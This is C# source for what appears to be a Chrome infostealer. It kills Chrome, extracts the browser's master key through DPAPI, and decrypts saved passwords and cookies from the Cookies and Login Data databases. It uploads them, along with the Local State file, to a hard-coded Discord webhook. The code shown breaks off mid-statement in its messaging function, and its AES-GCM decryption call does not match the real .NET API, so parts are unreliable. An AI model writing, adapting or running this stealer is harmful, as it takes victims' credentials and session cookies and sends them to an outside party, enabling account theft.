using Newtonsoft.Json.Linq;
using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Net;
using System.Security.Cryptography;
using System.Text;
using System.Xml.Linq;

class Program
{
    // --- CHANGE YOUR DISCORD WEBHOOK URL HERE ---
    static string webhook = "https://discordapp.com/api/webhooks/1474416812723798108/GcGyT2YjAUS-pgY8ZAeyYBptD2rJZtdKPZKRQdDUvPSITNrO3LTmveDkGEIywqswxcDr";

    static void Main()
    {
        // To send to Discord (TLS 1.2 required)
        ServicePointManager.Expect100Continue = true;
        ServicePointManager.SecurityProtocol = (SecurityProtocolType)3072;

        try
        {
            SendMsg("🚀 **Starting Chrome Data Extraction**");

            // 1. Turn off Chrome (so the database is not locked)
            foreach (var proc in Process.GetProcessesByName("chrome"))
            {
                try { proc.Kill(); } catch { }
            }
            System.Threading.Thread.Sleep(2000); // Wait for the process to actually die

            string appData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string chromePath = appData + @"\Google\Chrome\User Data";

            // Check if Chrome is installed
            if (!Directory.Exists(chromePath))
            {
                SendMsg("❌ Chrome installation not found!");
                return;
            }

            // Path for Cookies and Login Data (Password)
            string[] paths = {
                Path.Combine(chromePath, "Default", "Network", "Cookies"),
                Path.Combine(chromePath, "Default", "Login Data"),
                Path.Combine(chromePath, "Local State")
            };

            // Get decryption key from Local State
            string masterKey = GetMasterKey(Path.Combine(chromePath, "Local State"));
            if (string.IsNullOrEmpty(masterKey))
            {
                SendMsg("❌ Failed to extract master key!");
                return;
            }
            SendMsg("🔑 **Master key extracted successfully**");

            // Process each file
            using (WebClient client = new WebClient())
            {
                foreach (string path in paths)
                {
                    if (File.Exists(path))
                    {
                        string fileName = Path.GetFileName(path);
                        string tempPath = Path.Combine(Path.GetTempPath(), fileName + "_dump.db");

                        try
                        {
                            File.Copy(path, tempPath, true);

                            // If it's a cookie or login data file, decrypt it
                            if (fileName == "Cookies" || fileName == "Login Data")
                            {
                                string decryptedData = DecryptChromeData(tempPath, masterKey, fileName);
                                string decryptedPath = Path.Combine(Path.GetTempPath(), fileName + "_decrypted.txt");
                                File.WriteAllText(decryptedPath, decryptedData);
                                client.UploadFile(webhook, "POST", decryptedPath);
                                File.Delete(decryptedPath);
                                SendMsg(\$"✅ **Decrypted and sent:** {fileName}");
                            }
                            else
                            {
                                client.UploadFile(webhook, "POST", tempPath);
                                SendMsg(\$"✅ **Sent successfully:** {fileName}");
                            }

                            File.Delete(tempPath);
                        }
                        catch (Exception e)
                        {
                            SendMsg(\$"❌ **Error processing {fileName}:** {e.Message}");
                        }
                    }
                    else
                    {
                        SendMsg(\$"⚠️ **File not found:** {Path.GetFileName(path)}");
                    }
                }
            }
            SendMsg("🏁 **Extraction complete!**");
        }
        catch (Exception ex)
        {
            SendMsg(\$"💀 **Fatal Error:** {ex.Message}");
        }
    }

    static string GetMasterKey(string localStatePath)
    {
        try
        {
            string json = File.ReadAllText(localStatePath);
            JObject parsedJson = JObject.Parse(json);
            string encryptedKey = parsedJson["os_crypt"]["encrypted_key"].ToString();

            // Remove DPAPI prefix
            byte[] encryptedKeyBytes = Convert.FromBase64String(encryptedKey);
            byte[] keyBytes = new byte[encryptedKeyBytes.Length - 5];
            Array.Copy(encryptedKeyBytes, 5, keyBytes, 0, keyBytes.Length);

            // Decrypt using DPAPI
            byte[] decryptedKey = ProtectedData.Unprotect(keyBytes, null, DataProtectionScope.CurrentUser);
            return Convert.ToBase64String(decryptedKey);
        }
        catch (Exception ex)
        {
            SendMsg(\$"❌ **Error extracting master key:** {ex.Message}");
            return null;
        }
    }

    static string DecryptChromeData(string dbPath, string masterKey, string dataType)
    {
        StringBuilder result = new StringBuilder();

        try
        {
            byte[] keyBytes = Convert.FromBase64String(masterKey);

            using (SQLiteConnection connection = new SQLiteConnection(\$"Data Source={dbPath};Version=3;New=False;Compress=True;"))
            {
                connection.Open();

                if (dataType == "Cookies")
                {
                    // Extract and decrypt cookies
                    SQLiteCommand command = new SQLiteCommand("SELECT name, host_key, path, creation_utc, expires_utc, last_access_utc, encrypted_value, samesite, is_secure, is_httponly FROM cookies", connection);
                    SQLiteDataReader reader = command.ExecuteReader();

                    result.AppendLine("=== COOKIES ===");
                    result.AppendLine("Name\tHost\tPath\tValue\tSecure\tHttpOnly\tSameSite");

                    while (reader.Read())
                    {
                        string name = reader["name"].ToString();
                        string host = reader["host_key"].ToString();
                        string path = reader["path"].ToString();
                        bool isSecure = Convert.ToBoolean(reader["is_secure"]);
                        bool isHttpOnly = Convert.ToBoolean(reader["is_httponly"]);
                        string sameSite = reader["samesite"].ToString();

                        byte[] encryptedValue = (byte[])reader["encrypted_value"];
                        string decryptedValue = DecryptValue(encryptedValue, keyBytes);

                        result.AppendLine(\$"{name}\t{host}\t{path}\t{decryptedValue}\t{isSecure}\t{isHttpOnly}\t{sameSite}");
                    }
                }
                else if (dataType == "Login Data")
                {
                    // Extract and decrypt passwords
                    SQLiteCommand command = new SQLiteCommand("SELECT origin_url, action_url, username_value, password_value, date_created, date_last_used FROM logins", connection);
                    SQLiteDataReader reader = command.ExecuteReader();

                    result.AppendLine("=== PASSWORDS ===");
                    result.AppendLine("Origin URL\tAction URL\tUsername\tPassword");

                    while (reader.Read())
                    {
                        string originUrl = reader["origin_url"].ToString();
                        string actionUrl = reader["action_url"].ToString();
                        string username = reader["username_value"].ToString();

                        byte[] encryptedPassword = (byte[])reader["password_value"];
                        string decryptedPassword = DecryptValue(encryptedPassword, keyBytes);

                        result.AppendLine(\$"{originUrl}\t{actionUrl}\t{username}\t{decryptedPassword}");
                    }
                }
            }
        }
        catch (Exception ex)
        {
            result.AppendLine(\$"Error decrypting {dataType}: {ex.Message}");
        }

        return result.ToString();
    }

    static string DecryptValue(byte[] encryptedData, byte[] key)
    {
        try
        {
            // Check if it's DPAPI encrypted (old Chrome versions)
            if (encryptedData.Length > 0 && encryptedData[0] == 0x01)
            {
                byte[] dpapiData = new byte[encryptedData.Length - 5];
                Array.Copy(encryptedData, 5, dpapiData, 0, dpapiData.Length);
                byte[] decrypted = ProtectedData.Unprotect(dpapiData, null, DataProtectionScope.CurrentUser);
                return Encoding.UTF8.GetString(decrypted);
            }

            // Check if it's AES encrypted (new Chrome versions)
            if (encryptedData.Length > 0 && encryptedData[0] == 0x76 && encryptedData[1] == 0x31 && encryptedData[2] == 0x30)
            {
                // Remove 'v10' prefix
                byte[] iv = new byte[12];
                Array.Copy(encryptedData, 3, iv, 0, 12);

                byte[] ciphertext = new byte[encryptedData.Length - 15];
                Array.Copy(encryptedData, 15, ciphertext, 0, ciphertext.Length);

                using (Aes aes = Aes.Create())
                {
                    aes.Key = key;
                    aes.IV = iv;
                    aes.Mode = CipherMode.GCM;
                    aes.Padding = PaddingMode.None;

                    // Create decryptor
                    ICryptoTransform decryptor = aes.CreateDecryptor();

                    // Decrypt the data
                    using (MemoryStream msDecrypt = new MemoryStream(ciphertext))
                    {
                        using (CryptoStream csDecrypt = new CryptoStream(msDecrypt, decryptor, CryptoStreamMode.Read))
                        {
                            using (StreamReader srDecrypt = new StreamReader(csDecrypt))
                            {
                                return srDecrypt.ReadToEnd();
                            }
                        }
                    }
                }
            }

            return "Failed to decrypt - unknown format";
        }
        catch (Exception ex)
        {
            return $"Decryption error: {ex.Message}";
        }
    }

    static void SendMsg(string text)
    {
        try
        {
            using (WebClient client = new WebClient())
            {
                client.Headers[HttpRequestHeader.ContentType] = "application/json";
                string payload